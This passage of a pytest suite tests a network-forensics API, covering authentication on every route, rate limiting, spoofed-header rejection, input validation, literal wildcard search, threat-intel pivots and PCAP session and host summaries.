            assert not_an_ip.status_code == 200 and not_an_ip.json()["hits"] == 0
            ipv6 = await client.get("/api/v1/investigations/forensics/pivot", params={"query": "2606:4700::1111", "ioc_type": "IPv6"})
            assert ipv6.status_code == 200 and ipv6.json()["type"] == "IPv6 (External)"  # not "Socket"
    finally:
        event.remove(async_engine.sync_engine, "before_cursor_execute", record)


@pytest.mark.asyncio
async def test_identity_headers_and_rate_limit_are_enforced(monkeypatch):
    async with _client(**_read_auth(monkeypatch)) as client:
        spoofed = await client.get("/api/v1/investigations", headers={"X-Authentik-Groups": "palantir-admin"})
        assert spoofed.status_code == 400
        monkeypatch.setattr(settings, "API_RATE_LIMIT_PER_MINUTE", 2)
        limiter.hits.clear()
        who = {"X-Forwarded-For": "198.51.100.77"}
        statuses = [(await client.get("/api/v1/metrics/schema", headers=who)).status_code for _ in range(3)]
        assert statuses == [200, 200, 429]
        assert (await client.get("/healthz", headers=who)).status_code == 200


def test_rate_limit_window_resets():
    window = RateLimiter()
    assert window.retry_after("a", 1, 120.0) == 0
    assert window.retry_after("a", 1, 150.0) == 30
    assert window.retry_after("a", 1, 180.0) == 0


@pytest.mark.asyncio
async def test_every_api_route_rejects_anonymous_and_bogus_tokens(monkeypatch):
    _read_auth(monkeypatch)
    limiter.hits.clear()
    checked = 0
    async with _client() as client:
        for template, operations in app.openapi()["paths"].items():
            # The heartbeat authenticates with an HMAC signature (tests/test_heartbeat.py).
            if not template.startswith("/api/v1") or template == "/api/v1/nodes/heartbeat":
                continue
            path = re.sub(r"\{[^}]+\}", "1", template)
            for method in operations:
                for headers in ({}, {"Authorization": "Bearer " + "z" * 40}):
                    response = await client.request(method, path, headers=headers, json={})
                    assert response.status_code == 401, (method, template, response.status_code)
                    checked += 1
    assert checked > 40


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "ioc_type, pattern, stored_type, stored_pattern",
    [("cidr", "198.51.100.0/24", "ipv4", "198.51.100.0/24"), ("cidr", "2001:db8::/32", "ipv6", "2001:db8::/32"),
     ("sha256", "A" * 64, "sha256", "a" * 64), ("ipv4", "8.8.8.8", "ipv4", "8.8.8.8")],
)
async def test_allowlist_entries_are_stored_under_a_type_the_database_accepts(ioc_type, pattern, stored_type, stored_pattern):
    from core.api_auth import get_api_role as role

    app.dependency_overrides[role] = lambda: "admin"
    try:
        async with _client() as client:
            created = await client.post("/api/v1/investigations/allowlist", json={"ioc_type": ioc_type, "pattern": pattern})
            assert created.status_code == 201, created.text
            assert (created.json()["ioc_type"], created.json()["pattern"]) == (stored_type, stored_pattern)
            assert (await client.delete(f"/api/v1/investigations/allowlist/{created.json()['id']}")).status_code == 204
    finally:
        app.dependency_overrides.pop(role, None)


@pytest.mark.asyncio
@pytest.mark.parametrize("ioc_type, pattern", [("cidr", "not-a-network"), ("sha256", "abc"), ("ipv4", "2001:db8::1"), ("port", "70000")])
async def test_a_malformed_allowlist_entry_is_refused_not_a_server_error(ioc_type, pattern):
    from core.api_auth import get_api_role as role

    app.dependency_overrides[role] = lambda: "admin"
    try:
        async with _client() as client:
            assert (await client.post("/api/v1/investigations/allowlist", json={"ioc_type": ioc_type, "pattern": pattern})).status_code == 422
    finally:
        app.dependency_overrides.pop(role, None)


@pytest.mark.asyncio
async def test_values_the_database_cannot_hold_are_a_client_error_not_a_server_error(tmp_path, monkeypatch):
    from core.api_auth import get_api_role as role

    _ev, inv, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap([]), status="running")
    app.dependency_overrides[role] = lambda: "admin"
    base = f"/api/v1/investigations/{inv}/analysis/{run_id}"
    try:
        async with AsyncClient(transport=ASGITransport(app=app, raise_app_exceptions=False), base_url="http://test") as client:
            nul = await client.get(f"{base}/collections/flows", params={"q": "a\x00b"})
            huge = await client.get(f"{base}/artifacts/99999999999999999999/download")
    finally:
        app.dependency_overrides.pop(role, None)

    assert nul.status_code == 422 and huge.status_code == 422


@pytest.mark.asyncio
async def test_search_treats_percent_and_underscore_as_the_characters_they_are(tmp_path, monkeypatch):
    from core.api_auth import get_api_role as role
    from models.pcap_analysis import PcapIocs

    ev_id, inv, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap([]), status="running")
    with get_sync_session() as session:
        session.add_all(PcapIocs(run_id=run_id, evidence_id=ev_id, ioc_type="domain", ioc_value=value, context={})
                        for value in ("my_host.example", "myXhost.example", "100%.example", "1000.example"))
        session.commit()
    app.dependency_overrides[role] = lambda: "admin"
    try:
        async with _client() as client:
            async def count(term):
                response = await client.get(f"/api/v1/investigations/{inv}/analysis/{run_id}/collections/iocs", params={"q": term})
                return response.json()["total_count"]

            assert (await count("my_host"), await count("100%"), await count("_"), await count("%")) == (1, 1, 1, 1)
    finally:
        app.dependency_overrides.pop(role, None)


@pytest.mark.asyncio
async def test_a_pivot_verdict_comes_from_the_exact_indicator_and_the_chosen_run(tmp_path, monkeypatch):
    from models.pcap_analysis import PcapIocs

    ev_id, _inv, run_a = _seed_run(tmp_path, monkeypatch, make_custom_pcap([]), status="running")
    _ev2, _inv2, run_b = _seed_run(tmp_path, monkeypatch, make_custom_pcap([]), status="running")
    tag = uuid4().hex[:6]
    listed = {"providers": [{"provider": "Spamhaus DROP", "description": "Listed by Spamhaus DROP"}], "description": "Listed"}
    with get_sync_session() as session:
        session.add_all([
            PcapIocs(run_id=run_a, evidence_id=ev_id, ioc_type="ipv4", ioc_value="18.8.8.80", context={}, threat_intel_match=listed),
            PcapIocs(run_id=run_a, evidence_id=ev_id, ioc_type="domain", ioc_value=f"{tag}-bad.example.net", context={}, threat_intel_match=listed),
            PcapIocs(run_id=run_b, evidence_id=ev_id, ioc_type="domain", ioc_value=f"{tag}-bad.example.net", context={}),
        ])
        session.commit()
    async with _client(**_read_auth(monkeypatch)) as client:
        def pivot(**params):
            return client.get("/api/v1/investigations/forensics/pivot", params=params)

        neighbour = (await pivot(query="8.8.8.8")).json()
        assert neighbour["threat_level"] == "INFO" and neighbour["iocs"] == []  # "18.8.8.80" merely contains "8.8.8.8"
        wildcard = (await pivot(query="%")).json()
        assert wildcard["iocs"] == [] and wildcard["threat_level"] == "INFO"
        exact = (await pivot(query=f"{tag.upper()}-BAD.example.net", run_id=run_a)).json()
        assert exact["threat_level"] == "WARNING" and len(exact["iocs"]) == 1
        other_run = (await pivot(query=f"{tag}-bad.example.net", run_id=run_b)).json()
        assert other_run["threat_level"] == "INFO"  # run B saw the name but nothing listed it there


@pytest.mark.asyncio
async def test_the_overview_counts_cleartext_logins_and_arp_dhcp_records(tmp_path, monkeypatch):
    ev_id, inv_id, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap([]), status="complete")
    with get_sync_session() as session:
        for kind, meta in (("cleartext_login", {"protocol": "ftp", "username": "a"}), ("cleartext_login", {"protocol": "ftp", "username": "b"}),
                           ("arp_binding", {"ip": "10.0.0.1", "mac": "aa:aa:aa:aa:aa:01"}), ("dhcp_server", {"server_id": "10.0.0.1"}),
                           ("ssh_hassh", {"role": "client"}), ("ntlm_auth", {"username": "a"}), ("smb_session", {"client": "c"}), ("kerberos_activity", {"client": "c"})):
            session.add(PcapArtifacts(run_id=run_id, evidence_id=ev_id, artifact_type=kind, metadata_json=meta, is_complete=True))
        session.commit()
    async with _client(**_read_auth(monkeypatch)) as client:
        response = await client.get(f"/api/v1/investigations/{inv_id}/analysis/{run_id}", params={"include_records": False})

    artifacts = response.json()["metrics_summary"]["artifacts"]
    assert (artifacts["total"], artifacts["cleartext_logins"], artifacts["local_network_records"], artifacts["windows_auth_records"]) == (8, 2, 2, 3)
    assert artifacts["ssh_handshakes"] == 1


@pytest.mark.asyncio
async def test_a_session_stream_shows_what_each_side_sent_and_stays_inside_its_run(tmp_path, monkeypatch):
    packets = _conversation(50300, 80, b"GET /a HTTP/1.1\r\nHost: h.test\r\n\r\n", b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
    ev_id, inv_id, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap(packets))
    pcap_analysis_parse_capture(ev_id, run_id=run_id)
    base = f"/api/v1/investigations/{inv_id}/analysis/{run_id}"

    async with _client(**_analyst_auth(monkeypatch)) as client:
        listed = (await client.get(f"{base}/collections/sessions")).json()["items"]
        session_id = listed[0]["id"]
        view = await client.get(f"{base}/sessions/{session_id}/stream")
        capped = await client.get(f"{base}/sessions/{session_id}/stream", params={"max_bytes": 10})
        too_big = await client.get(f"{base}/sessions/{session_id}/stream", params={"max_bytes": 10**9})
        unknown = await client.get(f"{base}/sessions/{session_id + 10**6}/stream")
        other_run = await client.get(f"/api/v1/investigations/{inv_id}/analysis/{'0' * 32}/sessions/{session_id}/stream")

    assert view.status_code == 200
    body = view.json()
    assert [segment["direction"] for segment in body["segments"]] == ["client", "server"]
    assert base64.b64decode(body["segments"][0]["data_b64"]).startswith(b"GET /a")
    assert view.headers["cache-control"] == "no-store"
    assert capped.json()["shown_bytes"] == 10 and capped.json()["truncated"] is True
    assert too_big.status_code == 422
    assert unknown.status_code == 404 and other_run.status_code == 404


@pytest.mark.asyncio
async def test_the_host_summary_gives_each_host_its_snapshots_and_worst_score(tmp_path, monkeypatch):
    ev_id, inv_id, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap([]), status="complete")
    with get_sync_session() as session:
        node_id = session.get(PcapAnalysisRuns, session.execute(select(PcapAnalysisRuns.id).where(PcapAnalysisRuns.run_id == run_id)).scalar_one()).node_id
        session.add(PcapSeverityScores(run_id=run_id, evidence_id=ev_id, investigation_id=inv_id, overall_score=7.0, overall_severity="high",
                                       factors={}, top_risk_factors=[], composite_weights={}))
        quiet = MonitoredNode(hostname=f"quiet-{uuid4().hex[:8]}", collector_url="http://127.0.0.1:20001", active=False)
        session.add(quiet)
        session.commit()
        quiet_id = quiet.id

    async with _client(**_read_auth(monkeypatch)) as client:
        reply = await client.get("/api/v1/nodes/evidence-summary")

    assert reply.status_code == 200
    by_node = {row["node_id"]: row for row in reply.json()}
    assert by_node[node_id]["snapshots"] == 1 and by_node[node_id]["worst_score"] == 70 and by_node[node_id]["worst_severity"] == "high"
    assert by_node[node_id]["last_captured_at"] is not None
    assert quiet_id not in by_node  # a host with no evidence has no row; the page says so instead of inventing a zero
